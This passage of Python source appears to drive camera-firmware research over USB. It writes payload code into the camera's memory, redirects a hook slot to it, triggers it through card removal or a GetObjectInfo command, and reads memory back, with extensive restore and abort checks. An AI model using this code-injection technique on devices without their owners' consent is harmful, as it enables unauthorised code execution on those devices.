    o1 = read_blocks(RO_OUT_OFF, RO_OUT_BLOCKS)
    _ = read_block(HOOK_OFF)
    o2 = read_blocks(RO_OUT_OFF, RO_OUT_BLOCKS)
    if o1 is None or o2 is None or o1 != o2:
        return fail(RC_RO_STABILITY,
                    "the output region is not stable (the 26-block reads differ)",
                    restore_first=False)
    if list(o1) == pre:
        log("output region: already holds the P1 pre-state (a previous round ran)")
    elif all(w == 0 for b in o1 for w in b):
        log("output region: all-zero (fresh state)")
    else:
        log("WARNING: the output region holds non-zero data that is neither all-zero nor "
            "the P1 pre-state; P1 overwrites it (T-245 section 4.5: the stability read is "
            "the live guard, not ownership)")
    tail0 = read_block(RO_TAIL_OFF)
    if tail0 is None:
        return fail(RC_RO_READBACK, "the baseline COLDDATA tail read failed", restore_first=False)
    log(f"baseline COLDDATA tail: {tail0[0]:#010x} (byte-14 health)")

    # -- P1 the code and the output pre-state --------------------------------
    for i, blk in enumerate(readout_install_blocks()):
        code, _ = link.write16(RO_A_OFF + 16 * i, blk)
        if code != 0x2001:
            return fail(RC_RO_CODE_WRITE, f"code block {i} write failed ({code:#06x})",
                        restore_first=False)
    if not code_blocks_ok("P1 code verify"):
        return fail(RC_RO_CODE_WRITE, "the code read-back is not the T-245 image",
                    restore_first=False)
    for i, blk in enumerate(readout_prestate_blocks()):
        code, _ = link.write16(RO_OUT_OFF + 16 * i, blk)
        if code != 0x2001:
            return fail(RC_RO_OUT_WRITE, f"output block {i} write failed ({code:#06x})",
                        restore_first=False)
    got = read_blocks(RO_OUT_OFF, RO_OUT_BLOCKS)
    if got is None or [tuple(b) for b in got] != pre:
        return fail(RC_RO_OUT_WRITE, "the output pre-state did not read back",
                    restore_first=False)
    log(f"P1: {RO_CODE_BLOCKS} code + {RO_OUT_BLOCKS} output blocks written and verified")

    # -- P2 the merged pop: the payload must NOT run -------------------------
    if not install(MERGED_GADGET, f"merged gadget {MERGED_GADGET:#010x}"):
        return RC_RO_MERGED_INSTALL
    if not freshness("post-install freshness"):
        return fail(RC_RO_STABILITY, "the code freshness re-read failed after the hook install")
    heads_pre = read_heads()
    log(f"pre-merged-pop heads: {heads_pre}")
    _pause("OWNER: remove the card now (card-OUT); the merged pop runs DCCSW then ICIALLU",
           link, confirm)
    heads_post = read_heads()
    log(f"post-merged-pop heads: {heads_post}")
    if heads_pre is None or heads_post is None or heads_pre == heads_post:
        return fail(RC_RO_MERGED_NO_FREE,
                    f"the heads did not move at the merged pop (pre={heads_pre}, "
                    f"post={heads_post}) - the merged invocation did not run")
    st = read_state()
    out = read_blocks(RO_OUT_OFF, RO_OUT_BLOCKS)
    if st is None or out is None:
        return fail(RC_RO_READBACK, "a post-merged-pop read failed")
    if st != (RO_SEED, 0, 0, 0):
        return fail(RC_RO_MERGED_COUNTER,
                    f"the payload state moved during the merged pop ({st}); it must stay "
                    f"({RO_SEED:#010x}, 0, 0, 0)")
    if [tuple(b) for b in out] != pre:
        return fail(RC_RO_MERGED_OUTPUT,
                    "the output region changed at the merged pop - the payload must not "
                    "have run (the hook never held it)")
    if not code_blocks_ok("post-merged-pop code"):
        return fail(RC_RO_MERGED_OUTPUT, "the code changed at the merged pop")
    if not restore():
        log("ABORT: restore after the merged pop failed - do NOT reseat until the +0x890 "
            "slot is verified restored")
        return RC_RO_MERGED_RESTORE
    _pause("OWNER: reinsert the card; wait for the mount to settle", link, confirm)
    out = read_blocks(RO_OUT_OFF, RO_OUT_BLOCKS)
    if out is None or [tuple(b) for b in out] != pre:
        return fail(RC_RO_MERGED_POST_MOUNT,
                    "the output region changed after the mount (ANOMALY per T-245 section 8)")

    # -- P3 the payload pop and the read-back sweep --------------------------
    if not code_blocks_ok("pre-payload code"):
        return fail(RC_RO_PAYLOAD_CODE, "the code is not the image before the payload pop")
    if not install(RO_A_VA, "read-out payload"):
        return RC_RO_PAYLOAD_INSTALL
    if not freshness("post-install freshness"):
        return fail(RC_RO_STABILITY, "the code freshness re-read failed after the payload install")
    heads_pre = read_heads()
    log(f"pre-payload heads (the trailer F0/U0 reference): {heads_pre}")
    _pause("OWNER: remove the card now (the read-out payload runs once per freed node)",
           link, confirm)
    st = read_state()
    out = read_blocks(RO_OUT_OFF, RO_OUT_BLOCKS)
    heads_post = read_heads()
    tail1 = read_block(RO_TAIL_OFF)
    log(f"post-payload heads: {heads_post}")
    log(f"post-payload state: counter {st[0]:#010x}, index {st[1]}, last {st[2]:#010x}"
        if st is not None else "post-payload state: read failed")
    if heads_pre is None or heads_post is None or heads_pre == heads_post:
        return fail(RC_RO_PAYLOAD_NO_FREE,
                    f"the heads did not move at the payload pop (pre={heads_pre}, "
                    f"post={heads_post}) - the hook did not run")
    if not code_blocks_ok("payload post-pop code"):
        return fail(RC_RO_PAYLOAD_CODE, "the code changed at the payload pop")
    if st is None or out is None or tail1 is None:
        return fail(RC_RO_READBACK, "a post-payload read failed")
    sweep = readout_sweep(st, [list(b) for b in out], heads_pre)
    for c in sweep["checks"]:
        log(f"SWEEP {'PASS' if c['ok'] else 'FAIL'}  {c['name']}"
            + (f"  ({c['detail']})" if c["detail"] else ""))
    log(readout_result_line(sweep))
    result_rc = {"PASS": 0, "INCONCLUSIVE": RC_RO_INCONCLUSIVE,
                 "ANOMALY": RC_RO_ANOMALY}[sweep["label"]]
    post_state, post_out = st, out
    log(f"post-payload COLDDATA tail: {tail1[0]:#010x}")
    if not restore():
        log("ABORT: final restore failed - do NOT reseat until the hook is verified")
        return RC_RO_PAYLOAD_RESTORE
    _pause("OWNER: reinsert the card", link, confirm)
    out2 = read_blocks(RO_OUT_OFF, RO_OUT_BLOCKS)
    if out2 is None or out2 != post_out:
        log("ABORT: the output region changed after the reseat (ANOMALY per T-245 section 8)")
        return RC_RO_PAYLOAD_POST_MOUNT
    log("post-mount output: unchanged from the post-pop capture")

    # -- P4 final reads and the classification -------------------------------
    st2 = read_state()
    hook1 = read_block(HOOK_OFF)
    heads1 = read_heads()
    tail2 = read_block(RO_TAIL_OFF)
    log(f"final state: counter {st2[0]:#010x}, index {st2[1]}, last {st2[2]:#010x}"
        if st2 is not None else "final state: read failed")
    log("final hook block: "
        + (" ".join(f"{w:08X}" for w in hook1) if hook1 is not None else "read failed"))
    log(f"final heads: {heads1}")
    rc = result_rc
    if st2 != post_state:
        log("ANOMALY: the counter/state moved after the reseat - the payload must not "
            "have run again")
        rc = RC_RO_ANOMALY
    if hook1 != tuple(FAMILY):
        log("ANOMALY: the final hook block is not the installed family")
        rc = RC_RO_FINAL
    if tail2 != tail0:
        # The COLDDATA tail is a health observation, not part of the T-245
        # section 8 outcome list; report a change but do not reclassify the round.
        log(f"NOTE: the COLDDATA tail block changed during the round "
            f"({tail0[0]:#010x} -> {tail2[0]:#010x}); compare it before the next round")
    return rc


def _round_body_memread(link: "Link", state: dict[str, bool], confirm=None,
                        mode: int = 0, arg0: int = 0, arg1: int = 0) -> int:
    """The T-249 memory-read round: merged pop, then the payload pop + capture.

    Every abort restores and logs the family first (T-244 discipline); the family
    is restored before every reseat cue.  The request block is the P1 pre-state;
    the payload validates it and acts only on its first invocation.
    """

    def write_hook(words: list[int]) -> bool:
        state["hook_dirty"] = True
        code, _ = link.write16(HOOK_OFF, words)
        code2, params = link.read16(HOOK_OFF)
        ok = code == 0x2001 and code2 == 0x2001 and list(params[1:5]) == list(words)
        # T-307 D1: dirty = "not verified as the installed family" (an armed slot stays
        # dirty until a restore verifies), not "the last write failed to verify"
        state["hook_dirty"] = (not ok) or list(words) != FAMILY
        return ok

    def restore() -> bool:
        ok = write_hook(FAMILY)
        _safe_log("RESTORE +0x890 hook family: "
            + ("PASS - read back as the installed family" if ok else
               "FAIL - the slot did not read back as the installed family"))
        return ok

    def install(target: int, label: str) -> bool:
        # T-307 D5 + T-313 C-3 (no F1 post-guard re-verify here: the read-out /
        # memory-read rounds verify the whole code block with their own freshness
        # check after the install).
        for _attempt in range(3):
            if not _arm_guard_ok(state, link):
                log(f"{label}: NOT installed (the .brn guard refused)")
                return False
            if _guard_gen_ok(state, link):
                break
        else:
            log(f"{label}: NOT installed (the link reconnected across the .brn guard)")
            return False
        ok = write_hook(hook_block(target))
        if not _guard_gen_ok(state, link):
            log(f"{label}: the link reconnected during the arm -> restoring the slot")
            restore()
            return False
        log(f"{label}: {'installed' if ok else 'FAILED'}")
        return ok

    def read_block(off: int):
        code, params = link.read16(off)
        if code != 0x2001 or len(params) != 5:
            return None
        return tuple(int(w) & 0xFFFFFFFF for w in params[1:5])

    def read_blocks(off: int, count: int):
        out = []
        for i in range(count):
            b = read_block(off + 16 * i)
            if b is None:
                return None
            out.append(b)
        return out

    def read_heads():
        b = read_block(RO_HEADS_OFF)
        return None if b is None else (b[0], b[1])

    def code_blocks_ok(label: str) -> bool:
        got = read_blocks(MR_A_OFF, MR_IMAGE_BLOCKS)
        want = [tuple(b) for b in mr_install_blocks()]
        ok = got is not None and got == want
        log(f"{label}: {'PASS' if ok else 'FAIL'} - the 40 code blocks "
            f"{'are' if ok else 'are NOT'} the T-249 image")
        return ok

    def freshness(label: str) -> bool:
        want = mr_install_blocks()
        b0 = read_block(MR_A_OFF)
        b1 = read_block(MR_A_OFF + 16 * (MR_IMAGE_BLOCKS - 1))
        ok = b0 == tuple(want[0]) and b1 == tuple(want[-1])
        log(f"{label}: code freshness {'PASS' if ok else 'FAIL'}")
        return ok

    def fail(code: int, msg: str, restore_first: bool = True) -> int:
        log(f"ABORT: {msg}")
        if not restore_first:
            return code
        hook_now = read_block(HOOK_OFF)
        if hook_now is None or hook_now != tuple(FAMILY):
            if not restore():
                log("ABORT: the restore after the abort failed - do NOT reseat until the "
                    "+0x890 slot is verified restored")
                return RC_MR_RESTORE_FAILED
            log("abort path: the hook family is restored and verified")
        return code

    pre = [tuple(b) for b in mr_prestate_blocks(mode, arg0, arg1)]

    # -- P0 baseline ---------------------------------------------------------
    hook0 = read_block(HOOK_OFF)
    if hook0 != tuple(FAMILY):
        return fail(RC_MR_BASELINE, "the baseline hook block is not the installed family",
                    restore_first=False)
    heads0 = read_heads()
    if heads0 is None:
        return fail(RC_MR_BASELINE, "the baseline heads read failed", restore_first=False)
    log(f"baseline heads: free {heads0[0]:#010x}, in-use {heads0[1]:#010x}")
    c1 = read_block(MR_A_OFF)
    t1 = read_block(MR_A_OFF + 16 * (MR_IMAGE_BLOCKS - 1))
    _ = read_block(HOOK_OFF)
    c2 = read_block(MR_A_OFF)
    t2 = read_block(MR_A_OFF + 16 * (MR_IMAGE_BLOCKS - 1))
    if c1 is None or t1 is None or c2 is None or t2 is None or c1 != c2 or t1 != t2:
        return fail(RC_MR_STABILITY,
                    "the placement is not stable (the first/last block changed)",
                    restore_first=False)
    log("placement stable: " + " ".join(f"{w:08X}" for w in t1))
    o1 = read_blocks(MR_OUT_OFF, MR_OUT_BLOCKS)
    _ = read_block(HOOK_OFF)
    o2 = read_blocks(MR_OUT_OFF, MR_OUT_BLOCKS)
    if o1 is None or o2 is None or o1 != o2:
        return fail(RC_MR_STABILITY,
                    "the output region is not stable (the 88-block reads differ)",
                    restore_first=False)
    if list(o1) == pre:
        log("output region: already holds the P1 pre-state (a previous round ran)")
    elif all(w == 0 for b in o1 for w in b):
        log("output region: all-zero (fresh state)")
    else:
        log("WARNING: the output region holds non-zero data that is neither all-zero nor "
            "the P1 pre-state; P1 overwrites it (the stability read is the live guard)")
    tail0 = read_block(RO_TAIL_OFF)
    if tail0 is None:
        return fail(RC_MR_READBACK, "the baseline COLDDATA tail read failed",
                    restore_first=False)
    log(f"baseline COLDDATA tail: {tail0[0]:#010x} (byte-14 health)")
    sent0 = read_block(MR_SENTINEL_OFF)
    if sent0 is None:
        return fail(RC_MR_READBACK, "the baseline sentinel block read failed",
                    restore_first=False)
    log(f"baseline VFS+0x3E6 sentinel block: {' '.join(f'{w:08X}' for w in sent0)}")

    # -- P1 the code and the output pre-state --------------------------------
    for i, blk in enumerate(mr_install_blocks()):
        code, _ = link.write16(MR_A_OFF + 16 * i, blk)
        if code != 0x2001:
            return fail(RC_MR_WRITE, f"code block {i} write failed ({code:#06x})",
                        restore_first=False)
    if not code_blocks_ok("P1 code verify"):
        return fail(RC_MR_WRITE, "the code read-back is not the T-249 image",
                    restore_first=False)
    for i, blk in enumerate(mr_prestate_blocks(mode, arg0, arg1)):
        code, _ = link.write16(MR_OUT_OFF + 16 * i, blk)
        if code != 0x2001:
            return fail(RC_MR_WRITE, f"output block {i} write failed ({code:#06x})",
                        restore_first=False)
    got = read_blocks(MR_OUT_OFF, MR_OUT_BLOCKS)
    if got is None or [tuple(b) for b in got] != pre:
        return fail(RC_MR_WRITE, "the output pre-state did not read back",
                    restore_first=False)
    log(f"P1: {MR_IMAGE_BLOCKS} code + {MR_OUT_BLOCKS} output blocks written and verified")

    # -- P2 the merged pop: the payload must NOT run -------------------------
    if not install(MERGED_GADGET, f"merged gadget {MERGED_GADGET:#010x}"):
        return RC_MR_MERGED_STATE
    if not freshness("post-install freshness"):
        return fail(RC_MR_STABILITY, "the code freshness re-read failed after the hook install")
    heads_pre = read_heads()
    log(f"pre-merged-pop heads: {heads_pre}")
    _pause("OWNER: remove the card now (card-OUT); the merged pop runs DCCSW then ICIALLU",
           link, confirm)
    heads_post = read_heads()
    log(f"post-merged-pop heads: {heads_post}")
    if heads_pre is None or heads_post is None or heads_pre == heads_post:
        return fail(RC_MR_MERGED_NO_FREE,
                    f"the heads did not move at the merged pop (pre={heads_pre}, "
                    f"post={heads_post}) - the merged invocation did not run")
    st = read_block(MR_STATE_OFF)
    out = read_blocks(MR_OUT_OFF, MR_OUT_BLOCKS)
    if st is None or out is None:
        return fail(RC_MR_READBACK, "a post-merged-pop read failed")
    if st != (0, 0, MR_SEED, 0):
        return fail(RC_MR_MERGED_STATE,
                    f"the payload state moved during the merged pop ({st}); it must stay "
                    f"(0, 0, {MR_SEED:#010x}, 0)")
    if [tuple(b) for b in out] != pre:
        return fail(RC_MR_MERGED_STATE,
                    "the output region changed at the merged pop - the payload must not "
                    "have run (the hook never held it)")
    if not code_blocks_ok("post-merged-pop code"):
        return fail(RC_MR_MERGED_STATE, "the code changed at the merged pop")
    if not restore():
        log("ABORT: restore after the merged pop failed - do NOT reseat until the +0x890 "
            "slot is verified restored")
        return RC_MR_MERGED_RESTORE
    _pause("OWNER: reinsert the card; wait for the mount to settle", link, confirm)
    out = read_blocks(MR_OUT_OFF, MR_OUT_BLOCKS)
    if out is None or [tuple(b) for b in out] != pre:
        return fail(RC_MR_POST_MOUNT,
                    "the output region changed after the mount (ANOMALY)")

    # -- P3 the payload pop and the capture ----------------------------------
    if not code_blocks_ok("pre-payload code"):
        return fail(RC_MR_PAYLOAD_CODE, "the code is not the image before the payload pop")
    if not install(MR_A_VA, "memory-read payload"):
        return RC_MR_PAYLOAD_CODE
    if not freshness("post-install freshness"):
        return fail(RC_MR_STABILITY, "the code freshness re-read failed after the payload install")
    heads_pre = read_heads()
    log(f"pre-payload heads: {heads_pre}")
    _pause("OWNER: remove the card now (the memory-read payload runs once per freed node)",
           link, confirm)
    st = read_block(MR_STATE_OFF)
    res = read_block(MR_RESULT_OFF)
    res2 = read_block(MR_RESULT2_OFF)
    out = read_blocks(MR_OUT_OFF, MR_OUT_BLOCKS)
    heads_post = read_heads()
    tail1 = read_block(RO_TAIL_OFF)
    if st is not None:
        log(f"post-payload state: save_r0 {st[0]:#010x}, save_r1 {st[1]:#010x}, "
            f"counter {st[2]:#010x}, RES_STATE {st[3]:#x}")
    if res is not None:
        log(f"post-payload result: count {res[0]}, sum {res[1]:#010x}, magic {res[2]:#010x}, "
            f"echo0 {res[3]:#010x}")
    if S1SREAD and mode == 3 and res2 is not None:
        log(f"post-payload sparse: total {res[0]}, sum {res[1]:#010x}, "
            f"resume {res[3]}, next {res2[0]:#x}, desc {res2[1]:#010x}")
    log(f"post-payload heads: {heads_post}")
    if heads_pre is None or heads_post is None or heads_pre == heads_post:
        return fail(RC_MR_PAYLOAD_NO_FREE,
                    f"the heads did not move at the payload pop (pre={heads_pre}, "
                    f"post={heads_post}) - the hook did not run")
    if not code_blocks_ok("payload post-pop code"):
        return fail(RC_MR_PAYLOAD_CODE, "the code changed at the payload pop")
    if st is None or res is None or res2 is None or out is None or tail1 is None:
        return fail(RC_MR_READBACK, "a post-payload read failed")
    n = None
    if st[2] >= MR_SEED and st[2] - MR_SEED < 0x10000:
        n = st[2] - MR_SEED
    sweep = memread_sweep(st, [list(b) for b in out], n, mode, arg0, arg1)
    for c in sweep["checks"]:
        log(f"SWEEP {'PASS' if c['ok'] else 'FAIL'}  {c['name']}"
            + (f"  ({c['detail']})" if c["detail"] else ""))
    log(memread_result_line(sweep))
    result_rc = {"PASS": 0, "INCONCLUSIVE": RC_MR_INCONCLUSIVE,
                 "ANOMALY": RC_MR_ANOMALY}[sweep["label"]]
    post_state, post_out = st, out
    log(f"post-payload COLDDATA tail: {tail1[0]:#010x}")
    if not restore():
        log("ABORT: final restore failed - do NOT reseat until the hook is verified")
        return RC_MR_PAYLOAD_RESTORE
    _pause("OWNER: reinsert the card", link, confirm)
    out2 = read_blocks(MR_OUT_OFF, MR_OUT_BLOCKS)
    if out2 is None or out2 != post_out:
        log("ABORT: the output region changed after the reseat (ANOMALY)")
        return RC_MR_POST_MOUNT
    log("post-mount output: unchanged from the post-pop capture")

    # -- P4 final reads and the classification -------------------------------
    st2 = read_block(MR_STATE_OFF)
    hook1 = read_block(HOOK_OFF)
    heads1 = read_heads()
    tail2 = read_block(RO_TAIL_OFF)
    log(f"final state: {'read failed' if st2 is None else f'counter {st2[2]:#010x}, '
         f'RES_STATE {st2[3]:#x}'}")
    log("final hook block: "
        + (" ".join(f"{w:08X}" for w in hook1) if hook1 is not None else "read failed"))
    log(f"final heads: {heads1}")
    rc = result_rc
    if st2 != post_state:
        log("ANOMALY: the counter/state moved after the reseat - the payload must not "
            "have run again")
        rc = RC_MR_ANOMALY
    if hook1 != tuple(FAMILY):
        log("ANOMALY: the final hook block is not the installed family")
        rc = RC_MR_FINAL
    if tail2 != tail0:
        log(f"NOTE: the COLDDATA tail block changed during the round "
            f"({tail0[0]:#010x} -> {tail2[0]:#010x}); compare it before the next round")
    sent2 = read_block(MR_SENTINEL_OFF)
    if sent2 != sent0:
        log(f"NOTE: the VFS+0x3E6 sentinel block changed during the round "
            f"({' '.join(f'{w:08X}' for w in sent2) if sent2 else 'read failed'}); "
            "the output region starts 0x18 B above it, so this is FS activity, not ours")
    return rc


def _cleanup(link: "Link", state: dict[str, bool], rc: int) -> int:
    """Restore-first cleanup.  Never exits silently on an unverified hook."""
    if state.get("hook_dirty"):
        try:        # T-307 F3: the one pre-restore message swallows even a signal, so the restore runs
            log("cleanup: the +0x890 hook is dirty — attempting the family restore")
        except BaseException:
            pass
        old = link.retries
        link.retries = max(old, CLEANUP_RETRIES)
        try:
            ok = restore_hook(link)
        except LinkLost as exc:
            ok = False
            _safe_log(f"cleanup: the restore could not reach the camera: {exc}")
        except BaseException as exc:      # T-307 D4: a 2nd Ctrl-C / SIGTERM still warns
            ok = False
            _safe_log(f"cleanup: the restore attempt failed: {type(exc).__name__}: {exc}")
        finally:
            link.retries = old
        state["hook_dirty"] = not ok
        if ok:
            _safe_log("cleanup: the installed hook family was restored and verified")
        else:
            _safe_log("WARNING: the hook could NOT be verified restored — the +0x890 slot may "
                "still hold a host target.  Power-cycle the camera (the armed state is "
                "RAM-only); do NOT reseat the card or re-run until it has been power-cycled.")
            if rc == 0:
                rc = EXIT_CLEANUP_FAILED
    try:
        link.close_session()
    except Exception:
        pass
    link.close()
    return rc


def run_live(restore_only: bool, merged: bool = False,
             readout: bool = False, memread: bool = False, mem_mode: int = 0,
             mem_arg0: int = 0, mem_arg1: int = 0) -> int:
    if not restore_only and not preflight_images(False, readout, memread):
        return 2                                        # T-307 D7: before any USB access
    mod = _load_writer()
    link = Link(factory=mod.PtpUsb, port_reset=_usb_port_reset, log_fn=log)
    prev_handlers = install_termination_handlers()      # T-307 D3
    try:
        try:
            link.reconnect("startup: reset the port and open a fresh session")
        except LinkLost as exc:
            log(f"ABORT: cannot open the camera: {exc}")
            return 3
        if restore_only:
            try:
                if restore_hook(link):
                    log("restore: PASS")
                    return 0
                log("restore: CHECK MANUALLY")
                return 1
            except LinkLost as exc:
                log(f"ABORT: the restore could not reach the camera: {exc}")
                return 4
        # T-307 D5: the guard runs before ANY write and before every arm (in install()),
        # always with the slot verified restored, after the preceding reinsert/reconnect
        return run_round(link, merged=merged, readout=readout, memread=memread,
                         mem_mode=mem_mode, mem_arg0=mem_arg0, mem_arg1=mem_arg1,
                         guard=lambda: brn_guard(_ZpLinkIO(link), log))
    finally:
        restore_termination_handlers(prev_handlers)
        try:
            link.close_session()
        except Exception:
            pass
        link.close()


def plan_zeropop(mode: int, arg0: int, arg1: int) -> int:
    print("# T-280 zero-pop k=1 trigger - DRY RUN. No USB access. No window writes.")
    print(f"# slot: window 0x{ZP_HOOK_OFF:04X} (VA {REC_BASE + ZP_HOOK_OFF:#010x}); "
          f"installed worker {ZP_WORKER:#010x}; k1 pool [{ZP_K1_POOL[0]:#010x}, "
          f"{ZP_K1_POOL[1]:#010x})")
    print(f"# k1 image: {len(zp_image())} words at VA {MR_A_VA:#010x} (layout B, the T-255")
    print(f"#   safe span outside both name buffers); request/result at {MR_OUT_VA:#010x};")
    print(f"#   tail literal -> {ZP_WORKER:#010x}")
    print("# trigger: ONE 0x1008 GetObjectInfo on a JPG object (reply fileType 0x3801).")
    print("#   The camera's extension table (0x40B4AEC4) maps JPG/jpg -> 0x3801; the")
    print("#   handler opens only that type at 0x402E9BF8 -> wrapped open 0x401B8D08.")
    print("# Every 0x124A write is a 16-B RMW; dword 3 comes from the read immediately")
    print("# before the write (K0_BASE's node-0 link word; Failure F98).")
    print(f"# pooled-argument image: {MR_IMAGE_LEN} B sha256 {MR_IMAGE_SHA256}")
    if M4READ:
        print("# T-289 mode-4 outcomes (the C' contract):")
        print("#   PASS: RES_STATE 1, count 88, +0x34 == 0, +0x3C == 0, the eight words")
        print("#         at 0x00..0x1C vector-shaped (B/BLX or LDR-pc) - ROM/SRAM confirmed")
        print("#   INCONCLUSIVE: all-zero / all-0xFFFFFFFF / a short-period repeat; or")
        print("#         6-7/8 vector slots; or no vector table - report, do not retry")
        print("#   REFUSED: RES_STATE in 0xE0/0xE2/0xE3/0xE4/0xE5 - no table write happened;")
        print("#         +0x34/+0x3C carry the offending words; 0xE2 = the live CPU state")
        print("#         is not the twice-measured one - re-derive, do not retry")
        print("#   FAIL: no capture (hang or reboot at the read) - the battery-pull class;")
        print("#         volatile only; power-cycle, record the phase")
        print("#   ANOMALY: state 1 but count/sum/magic disagree - stop, no retry")
    _emit("STEP", comment="P0 OpenSession + 0x124A baseline (stability double-read)")
    _emit("CMD", OP_OPEN, [1], "OpenSession(1)")
    _emit("CMD", OP_RDWR, [ZP_HOOK_OFF], "baseline k1 hook grain [+0x124A]")
    _emit("CMD", OP_RDWR, [ZP_HOOK_OFF], "baseline re-read [+0x124A] (must equal)")
    _plan_emit_reads("output baseline read #1", MR_OUT_OFF, ZP_RES_BLOCKS)
    _emit("CMD", OP_RDWR, [ZP_HOOK_OFF], "separator read: 0x124A")
    _plan_emit_reads("output baseline read #2 (must equal)", MR_OUT_OFF, ZP_RES_BLOCKS)
    print()
    _emit("STEP", comment="P0b handles + one 0x1008 per handle until fileType 0x3801 (UNARMED)")
    _emit("CMD", 0x1007, [0x00010001, 0x00003800, 0x00000000],
          "GetObjectHandles(store 0x00010001); unfiltered if empty")
    _emit("CMD", 0x1008, [0], "GetObjectInfo(handle) per handle; reply[4:6] is the fileType")
    print()
    _emit("STEP", comment="P1 write the k1 image and the request pre-state; verify")
    _plan_emit_writes("WRITE k1 image block", MR_A_OFF, zp_install_blocks())
    _plan_emit_reads("verify k1 image block", MR_A_OFF, MR_IMAGE_BLOCKS)
    _plan_emit_writes("WRITE request block", MR_OUT_OFF, mr_prestate_blocks(mode, arg0, arg1))
    _plan_emit_reads("verify request block", MR_OUT_OFF, ZP_RES_BLOCKS)
    print()
    _emit("STEP", comment="P2 RMW-arm the merged gadget 0x40002740 and fire ONE 0x1008")
    _emit("CMD", OP_RDWR, [ZP_HOOK_OFF], "fresh 0x124A read (the dword-3 source)")
    _emit("CMD", OP_RDWR, [0x10000 | ZP_HOOK_OFF, MERGED_GADGET, 0, 0, 0],
          "write [merged gadget, pre1, pre2, pre3]")
    _emit("CMD", OP_RDWR, [ZP_HOOK_OFF], "verify the gadget arm")
    _emit("CMD", 0x1008, [0], "TRIGGER 1: GetObjectInfo(JPG handle) - fires the gadget")
    _emit("CMD", OP_RDWR, [ZP_HOOK_OFF], "post-gadget 0x124A read")
    _emit("CMD", OP_RDWR, [MR_OUT_OFF], "the pre-state MUST NOT have moved")
    print()
    _emit("STEP", comment="P3 RMW-arm the payload and fire ONE 0x1008")
    _emit("CMD", OP_RDWR, [ZP_HOOK_OFF], "fresh 0x124A read (the dword-3 source)")
    _emit("CMD", OP_RDWR, [0x10000 | ZP_HOOK_OFF] + [MR_A_VA, 0, 0, 0],
          "write [payload, pre1, pre2, pre3]")
    _emit("CMD", OP_RDWR, [ZP_HOOK_OFF], "verify the payload arm")
    _emit("CMD", 0x1008, [0], "TRIGGER 2: GetObjectInfo(JPG handle) - runs the payload")
    _plan_emit_reads("capture the request/result region", MR_OUT_OFF, ZP_RES_BLOCKS)
    print()
    _emit("STEP", comment="P4 RMW-restore the installed k1 worker and verify")
    _emit("CMD", OP_RDWR, [ZP_HOOK_OFF], "fresh 0x124A read (the dword-3 source)")
    _emit("CMD", OP_RDWR, [0x10000 | ZP_HOOK_OFF, ZP_WORKER, 0, 0, 0],
          "write [worker, 0, 0, fresh3]")
    _emit("CMD", OP_RDWR, [ZP_HOOK_OFF], "verify the restore")
    _emit("CMD", OP_CLOSE, [], "CloseSession")
    print("# pre-declared outcomes:")
    print("#  PASS       : the payload ran twice (counter seed+2 -- the deterministic")
    print("#               JPG path, T-283: the read open + the stat open -- RES_STATE 1,")
    print("#               saved r1 a k1 pool node; the sweep's hard checks pass")
    print("#  INCONCLUSIVE: no 0x3801 handle, the trigger did not open, or n=0; a pass is")
    print("#               not claimed and no retry is authorised")
    print("#  INCONCLUSIVE_ATTRIBUTION: n>2 (a stray open on top of the deterministic 2);")
    print("#               the")
    print("#               capture may still be usable but the trigger is not attributed")
    print("#  ANOMALY    : the pre-state moved at the gadget fire, an entry-state surprise,")
    print("#               or the slot did not stay at the written target")
    print("#  FAIL_RESTORE: the restore did not verify - do NOT reseat; power-cycle")
    print("#  (a camera hang is the T-279 wedge class: battery pull, stock reboot)")
    print("# dry run complete - nothing was sent")
    return 0


ZP_FAIL_RESTORE_MSG = (
    "FAIL_RESTORE — slot possibly armed — power-cycle the camera (the 0x124A slot may "
    "hold a host target; the armed state is RAM-only); do NOT reseat the card or re-run "
    "until it has been power-cycled")


def _zp_verdict(res):
    return res.get("verdict", "INCONCLUSIVE")


def _zp_restore(io, emit) -> tuple[bool, tuple | None]:
    code, blk = io.read16(ZP_HOOK_OFF)
    if code != 0x2001 or blk is None or len(blk) != 4:
        _safe_emit(emit, f"RESTORE: the 0x124A read failed ({code:#06x})")
        return False, None
    words = [ZP_WORKER, 0, 0, int(blk[3]) & 0xFFFFFFFF]
    code, _ = io.write16(ZP_HOOK_OFF, words)
    code2, back = io.read16(ZP_HOOK_OFF)
    ok = (code == 0x2001 and code2 == 0x2001 and back is not None
          and list(back) == words)
    _safe_emit(emit, "RESTORE 0x124A: " + ("PASS - read back as the installed k1 worker, dword3 "
                               f"{words[3]:#010x}" if ok else
                               "FAIL - the slot did not read back as restored"))
    return ok, (tuple(back) if back is not None else None)


def go_zeropop_run(io, mode: int, arg0: int, arg1: int, emit=print,
                   guard=None, guard_generation=None, guarded_at=None) -> dict:
    # P0/P0b/P1/P2/P3, then the restore-first finally.  `io` supplies
    # read16(off) -> (code, [4 words]), write16(off, words) -> (code, params),
    # cmd_data(op, params) -> (code, params, data).  It never sends 0x1025.
    #
    # T-313 C-3: ``guard`` is the caller's .brn guard, ``guard_generation`` the
    # link's fresh-session counter and ``guarded_at`` the generation the caller's
    # pre-round guard certified.  Every arm compares them: a reconnect since the
    # guard re-runs the guard when the 0x124A slot is restored, and fails closed
    # (restore + stop) when the slot holds the merged gadget (a guard's 0x1008
    # would fire it).  A reconnect during the arm write itself restores and stops
    # before the trigger.
    res = {"verdict": "INCONCLUSIVE", "reasons": [], "handle": None, "format": None,
           "objinfo": [], "blocks": {}, "state": None, "sweep": None,
           "entry_checks": [], "restore_ok": None, "n": None, "guard_gen": guarded_at}
    armed = False
    last_guarded = guarded_at

    def read_blk(off):
        code, blk = io.read16(off)
        if code != 0x2001 or blk is None or len(blk) != 4:
            return None
        return tuple(int(w) & 0xFFFFFFFF for w in blk)

    def read_blocks(off, count):
        out = []
        for i in range(count):
            b = read_blk(off + 16 * i)
            if b is None:
                return None
            out.append(b)
        return out

    def arm(target, expect0):
        nonlocal last_guarded
        if _C3_REGUARD and guard_generation is not None:
            g = guard_generation()
            if g != last_guarded:              # C-3: a reconnect since the guard
                if expect0 != ZP_WORKER:
                    res["reasons"].append(
                        "the link reconnected while the 0x124A slot held an armed target; "
                        "the .brn guard cannot be re-run safely -> restoring and stopping")
                    emit("BRN GUARD: the link reconnected with the slot ARMED -> cannot "
                         "re-run the guard safely -> restoring and stopping (nothing more armed)")
                    return False
                if guard is None or not guard():
                    res["reasons"].append(
                        "the .brn guard could not be re-run after a link reconnect -> "
                        "refusing to arm (fail-closed)")
                    emit("BRN GUARD: REFUSED after a reconnect -- nothing armed")
                    return False
                last_guarded = guard_generation()
